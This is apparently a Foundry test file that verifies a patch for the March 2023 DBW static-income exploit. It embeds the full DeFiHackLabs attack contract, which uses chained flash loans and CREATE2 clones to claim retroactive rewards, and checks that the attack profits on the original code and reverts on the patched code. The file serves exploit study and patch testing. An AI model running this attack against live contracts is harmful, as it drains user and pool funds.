// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "./../interface.sol";

// Patch verification for the DBW (Mar 2023) static-income exploit.
//
// The fix (patch/fix.diff): pledge_lp() settles the caller's pending static income
// (_staticIncome_, which also restarts the caller's clock) BEFORE it raises the caller's
// pledged LP and its DBW valuation (_user_convertLPToDBW), as transfer() already does
// for a recipient's DBW balance. Static income is
// "valuation x time since the caller's last checkpoint (_staticsTime)", so without the
// settle a freshly pledged LP position was paid for the whole time since the last
// checkpoint, even though it had been pledged for 0 seconds.
//
// The patched runtime in patch/runtime/<address>.hex is the patched source
// (patch/src/DBW.sol) compiled with the on-chain implementation's exact compiler
// settings; it is built by crypto-training's scripts/build-poc-patch.mjs and is the same
// code the EVM Playground runs in "Patched" mode. It is etched over the DBW
// implementation behind the proxy.
//
// Run offline: _shared/run_poc.sh 2023-03-DBW_exp --match-path test/DBW_patch.sol -vv

interface IDBWPatch is IERC20 {
    function pledge_lp(uint256 count) external;
    function getStaticIncome() external;
    function redemption_lp(uint256 count) external;
    function staticIncome(address user) external view returns (uint256, uint256);
    function _balances_lp(address user) external view returns (uint256);
    function _staticsTime(address user) external view returns (uint256);
}

IERC20 constant USDT_ = IERC20(0x55d398326f99059fF775485246999027B3197955);
IDBWPatch constant DBW_ = IDBWPatch(0xBF5BAea5113e9EB7009a6680747F2c7569dfC2D6);
Uni_Pair_V2 constant PAIR_ = Uni_Pair_V2(0x69D415FBdcD962D96257056f7fE382e432A3b540);
Uni_Router_V2 constant ROUTER_ = Uni_Router_V2(0x10ED43C718714eb63d5aA57B78B54704E256024E);
address constant DBW_IMPL = 0xb9EA86Ca6EE0b2f4030c26aB54b6C5eb62d5C629;

/// The DeFiHackLabs attack from test/DBW_exp.sol (ContractTest), moved into its own
/// contract so it can run against both versions. Calls and amounts are unchanged.
contract DBWAttacker {
    address constant dodo1 = 0xFeAFe253802b77456B4627F8c2306a9CeBb5d681;
    address constant dodo2 = 0x9ad32e3054268B849b84a8dBcC7c8f7c52E4e69A;
    address constant dodo3 = 0x26d0c625e5F5D6de034495fbDe1F6e9377185618;
    address constant dodo4 = 0x6098A5638d8D7e9Ed2f952d35B2b67c34EC6B476;
    Uni_Pair_V2 constant flashSwapPair = Uni_Pair_V2(0x618f9Eb0E1a698409621f4F487B563529f003643);
    uint256 dodo1FlashLoanAmount;
    uint256 dodo2FlashLoanAmount;
    uint256 dodo3FlashLoanAmount;
    uint256 dodo4FlashLoanAmount;
    uint256 PairFlashLoanAmount;
    PatchClaimRewardImpl RewardImpl;

    function run() external {
        RewardImpl = new PatchClaimRewardImpl();
        dodo1FlashLoanAmount = USDT_.balanceOf(dodo1);
        DVM(dodo1).flashLoan(0, dodo1FlashLoanAmount, address(this), new bytes(1));
    }

    function DPPFlashLoanCall(address, uint256, uint256, bytes calldata) external {
        if (msg.sender == dodo1) {
            dodo2FlashLoanAmount = USDT_.balanceOf(dodo2);
            DVM(dodo2).flashLoan(0, dodo2FlashLoanAmount, address(this), new bytes(1));
            USDT_.transfer(dodo1, dodo1FlashLoanAmount);
        } else if (msg.sender == dodo2) {
            dodo3FlashLoanAmount = USDT_.balanceOf(dodo3);
            DVM(dodo3).flashLoan(0, dodo3FlashLoanAmount, address(this), new bytes(1));
            USDT_.transfer(dodo2, dodo2FlashLoanAmount);
        } else if (msg.sender == dodo3) {
            dodo4FlashLoanAmount = USDT_.balanceOf(dodo4);
            DVM(dodo4).flashLoan(0, dodo4FlashLoanAmount, address(this), new bytes(1));
            USDT_.transfer(dodo3, dodo3FlashLoanAmount);
        } else if (msg.sender == dodo4) {
            PairFlashLoanAmount = 3_037_214_233_168_643_025_678_873;
            flashSwapPair.swap(PairFlashLoanAmount, 0, address(this), new bytes(1));
            USDT_.transfer(dodo4, dodo4FlashLoanAmount);
        }
    }

    function hook(address, uint256, uint256, bytes calldata) external {
        USDT_.approve(address(ROUTER_), type(uint256).max);
        DBW_.approve(address(ROUTER_), type(uint256).max);
        PAIR_.approve(address(ROUTER_), type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = address(USDT_);
        path[1] = address(DBW_);
        ROUTER_.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            800_000 * 1e18, 0, path, address(this), block.timestamp
        );
        ROUTER_.addLiquidity(
            address(USDT_), address(DBW_), USDT_.balanceOf(address(this)), DBW_.balanceOf(address(this)), 0, 0,
            address(this), block.timestamp
        );
        for (uint256 i; i < 18; ++i) {
            uint256 _salt = uint256(keccak256(abi.encodePacked(i)));
            bytes memory creationBytecode =
                abi.encodePacked(type(PatchMiniProxy).creationCode, abi.encode(address(RewardImpl)));
            bytes32 h = keccak256(abi.encodePacked(bytes1(0xff), address(this), _salt, keccak256(creationBytecode)));
            PAIR_.transfer(address(uint160(uint256(h))), PAIR_.balanceOf(address(this)));
            assembly {
                pop(create2(0, add(creationBytecode, 0x20), mload(creationBytecode), _salt))
            }
            (uint256 USDTReserve, uint256 DBWReserve,) = PAIR_.getReserves();
            uint256 DBWInPairAmount = DBW_.balanceOf(address(PAIR_));
            uint256 USDTTransferAmount = DBWInPairAmount * USDTReserve / DBWReserve - USDTReserve;
            USDT_.transfer(address(PAIR_), USDTTransferAmount);
            PAIR_.mint(address(this));
        }
        ROUTER_.removeLiquidity(
            address(USDT_), address(DBW_), PAIR_.balanceOf(address(this)), 0, 0, address(this), block.timestamp
        );
        path[0] = address(DBW_);
        path[1] = address(USDT_);
        ROUTER_.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            DBW_.balanceOf(address(this)), 0, path, address(this), block.timestamp
        );
        USDT_.transfer(address(flashSwapPair), PairFlashLoanAmount * 10_000 / 9999 + 1000);
    }
}

/// claimRewardImpl from test/DBW_exp.sol, unchanged: warm-up claim, +2 days, pledge, claim, redeem.
contract PatchClaimRewardImpl is Test {
    function exploit() public {
        PAIR_.approve(address(DBW_), type(uint256).max);
        DBW_.getStaticIncome();
        vm.warp(block.timestamp + 2 * 24 * 60 * 60); // bypass locktime Limit
        uint256 LPAmount = PAIR_.balanceOf(address(this));
        DBW_.pledge_lp(LPAmount); // send LP
        DBW_.getStaticIncome(); // claim reward
        DBW_.redemption_lp(LPAmount); // redeem LP
        PAIR_.transfer(msg.sender, LPAmount);
        DBW_.transfer(address(PAIR_), DBW_.balanceOf(address(this)));
    }
}

contract PatchMiniProxy {
    constructor(address claimRewardImpl) {
        (bool success,) = claimRewardImpl.delegatecall(abi.encodeWithSignature("exploit()"));
        require(success);
        selfdestruct(payable(tx.origin));
    }
}

contract DBWPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xb9ea86ca6ee0b2f4030c26ab54b6c5eb62d5c629.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 26_745_691);
        vm.label(address(USDT_), "USDT");
        vm.label(address(DBW_), "DBW");
        vm.label(address(PAIR_), "Pair");
        vm.label(DBW_IMPL, "DBW impl");
    }

    function _applyPatch() internal {
        vm.etch(DBW_IMPL, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// An honest EOA buys DBW with `usdt` USDT and adds liquidity; returns its LP balance.
    function _getLP(address user, uint256 usdt) internal returns (uint256 lp) {
        deal(address(USDT_), user, usdt);
        vm.startPrank(user);
        USDT_.approve(address(ROUTER_), type(uint256).max);
        DBW_.approve(address(ROUTER_), type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = address(USDT_);
        path[1] = address(DBW_);
        ROUTER_.swapExactTokensForTokensSupportingFeeOnTransferTokens(usdt / 2, 0, path, user, block.timestamp);
        ROUTER_.addLiquidity(
            address(USDT_), address(DBW_), USDT_.balanceOf(user), DBW_.balanceOf(user), 0, 0, user, block.timestamp
        );
        PAIR_.approve(address(DBW_), type(uint256).max);
        vm.stopPrank();
        lp = PAIR_.balanceOf(user);
    }

    /// One clone's step, done by a plain EOA: warm-up claim, wait 2 days, pledge, claim at once.
    /// Returns the DBW the claim paid for LP that was pledged 0 seconds earlier.
    function _pledgeThenClaimAtOnce(address user) internal returns (uint256 paid) {
        uint256 lp = _getLP(user, 20_000e18);
        vm.prank(user);
        DBW_.getStaticIncome(); // starts the user's clock (_staticsTime)
        vm.warp(block.timestamp + 2 days);
        uint256 before = DBW_.balanceOf(user);
        vm.startPrank(user);
        DBW_.pledge_lp(lp);
        DBW_.getStaticIncome();
        vm.stopPrank();
        paid = DBW_.balanceOf(user) - before;
    }

    /// Control: on the original code the attack nets ~21,699.52 USDT.
    function test_vulnerable_exploitDrainsDividends() public {
        uint256 reserveBefore = DBW_.balanceOf(address(DBW_));
        DBWAttacker attacker = new DBWAttacker{salt: bytes32(uint256(0xdb3))}(); // CREATE2: the fork state has code at the CREATE address
        attacker.run();
        uint256 profit = USDT_.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: attacker USDT profit", profit, 18);
        emit log_named_decimal_uint(
            "vulnerable: DBW paid out of the dividend reserve", reserveBefore - DBW_.balanceOf(address(DBW_)), 18
        );
        assertGt(profit, 21_000e18, "vulnerable DBW should pay the attacker");
    }

    /// Control: LP pledged 0 seconds ago is paid 2 days of static income.
    function test_vulnerable_freshPledgeIsPaidForPastTime() public {
        uint256 paid = _pledgeThenClaimAtOnce(makeAddr("mallory"));
        emit log_named_decimal_uint("vulnerable: DBW paid for 0s of pledging", paid, 18);
        assertGt(paid, 0, "vulnerable: a fresh pledge is paid retroactively");
    }

    /// The patched contract: the same attack earns nothing and reverts; no funds move.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 reserveBefore = DBW_.balanceOf(address(DBW_));
        uint256 pairUsdtBefore = USDT_.balanceOf(address(PAIR_));
        uint256 pairDbwBefore = DBW_.balanceOf(address(PAIR_));
        DBWAttacker attacker = new DBWAttacker{salt: bytes32(uint256(0xdb3))}(); // CREATE2: the fork state has code at the CREATE address
        vm.expectRevert(bytes("Pancake: INSUFFICIENT_LIQUIDITY_MINTED"));
        attacker.run();
        assertEq(USDT_.balanceOf(address(attacker)), 0, "attacker gets no USDT");
        assertEq(DBW_.balanceOf(address(DBW_)), reserveBefore, "dividend reserve untouched");
        assertEq(USDT_.balanceOf(address(PAIR_)), pairUsdtBefore, "pair USDT untouched");
        assertEq(DBW_.balanceOf(address(PAIR_)), pairDbwBefore, "pair DBW untouched");
        emit log_named_decimal_uint("patched: DBW dividend reserve (unchanged)", reserveBefore, 18);
    }

    /// The per-clone step on its own: a fresh pledge is no longer paid for time before it.
    function test_patched_freshPledgeEarnsNothingYet() public {
        _applyPatch();
        uint256 paid = _pledgeThenClaimAtOnce(makeAddr("mallory"));
        emit log_named_decimal_uint("patched: DBW paid for 0s of pledging", paid, 18);
        assertEq(paid, 0, "patched: no income for LP pledged 0 seconds ago");
    }

    /// Honest staking still works: pledged LP earns static income over time and can be redeemed.
    function test_patched_pledgeEarnsOverTimeAndRedeems() public {
        _applyPatch();
        address alice = makeAddr("alice");
        uint256 lp = _getLP(alice, 20_000e18);
        vm.prank(alice);
        DBW_.pledge_lp(lp);
        assertEq(DBW_._balances_lp(alice), lp, "LP pledged");
        assertEq(DBW_._staticsTime(alice), block.timestamp, "clock starts at the pledge");

        vm.warp(block.timestamp + 10 days);
        (uint256 count, uint256 countLP) = DBW_.staticIncome(alice);
        assertGt(count + countLP, 0, "10 days of pledging accrue income");
        uint256 before = DBW_.balanceOf(alice);
        vm.prank(alice);
        DBW_.getStaticIncome();
        assertEq(DBW_.balanceOf(alice) - before, count + countLP, "claim pays the accrued income");
        emit log_named_decimal_uint("patched: alice static income after 10 days", count + countLP, 18);

        vm.prank(alice);
        DBW_.redemption_lp(lp);
        assertEq(PAIR_.balanceOf(alice), lp, "LP redeemed");
        assertEq(DBW_._balances_lp(alice), 0, "nothing left pledged");
    }
}
